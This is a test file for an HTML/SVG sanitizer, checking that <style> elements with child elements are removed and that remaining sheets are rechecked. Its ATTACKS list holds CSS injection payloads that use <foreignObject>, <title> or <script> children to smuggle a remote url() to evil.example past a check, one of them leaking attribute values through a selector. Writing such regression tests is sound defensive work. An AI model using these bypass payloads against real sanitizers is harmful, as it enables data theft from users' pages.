// @vitest-environment node
/**
 * A `<style>` element is checked as the browser reads it (T30, #351
 * finding 3): one with an element child is removed whole, and every
 * `<style>` left after sanitizing is checked again. Before T30 the check
 * read the text before DOMPurify had processed the children, so a kept
 * `<title>` hid a remote `url()` from the browser's sheet but not from the
 * check, and a removed `<foreignObject>` joined the text around it into a
 * remote `url()` after the check: real Chrome then loaded it.
 */

import { JSDOM } from 'jsdom';
import { describe, expect, it } from 'vitest';

import { recheckStyles, sanitizeHtml, sanitizeSvg } from './sanitize.js';

const SVG = 'xmlns="http://www.w3.org/2000/svg"';

/** The two forms of #351 finding 3, inside an `<svg>`. */
const ATTACKS = [
  [
    'a removed child joining a remote url()',
    '<style>a[href*="k=a"]{background:u<foreignObject>x</foreignObject>rl(https://evil.example/leak)}</style>',
  ],
  [
    'a kept child hiding a remote url() from the check',
    '<style>a{background:url(<title>/x</title>https://evil.example/a)}</style>',
  ],
  [
    'a removed child splitting the scheme',
    '<style>p{background:url(htt<script>x</script>ps://evil.example/a)}</style>',
  ],
] as const;

describe('a <style> with element children', () => {
  it.each(ATTACKS)('sanitizeHtml removes one with %s', (_name, style) => {
    const out = sanitizeHtml(`<svg>${style}<rect></rect></svg><p>x</p>`);
    expect(out).toBe('<svg><rect></rect></svg><p>x</p>');
    expect(out).not.toContain('evil.example');
  });

  it.each(ATTACKS)('sanitizeSvg removes one with %s', (_name, style) => {
    const out = sanitizeSvg(`<svg ${SVG}>${style}<rect/></svg>`);
    expect(out).toBe(`<svg ${SVG}><rect/></svg>`);
  });

  it('removes one whose only child is a kept element, even with a local sheet', () => {
    expect(
      sanitizeSvg(
        `<svg ${SVG}><style>p{color:red}<title>t</title></style></svg>`,
      ),
    ).toBe(`<svg ${SVG}/>`);
  });

  it('keeps a text-only sheet, as Mermaid writes them', () => {
    const svg = `<svg ${SVG}><style>#m .node rect{fill:#eee;filter:url(#f)}</style><rect/></svg>`;
    expect(sanitizeSvg(svg)).toBe(svg);
    const html = '<svg><style>.a{fill:red}</style></svg><p>x</p>';
    expect(sanitizeHtml(html)).toBe(html);
  });
});

describe('the second pass over the sanitized output', () => {
  it('removes a sheet that is unsafe as the browser reads it, and keeps a safe one', () => {
    const { document } = new JSDOM('').window;
    const body = document.createElement('div');
    body.innerHTML =
      '<style>a{background:url(https://evil.example/a)}</style><style>p{color:red}</style><svg><style>p{}<title>t</title></style></svg>';
    recheckStyles(body);
    expect(body.innerHTML).toBe('<style>p{color:red}</style><svg></svg>');
  });
});
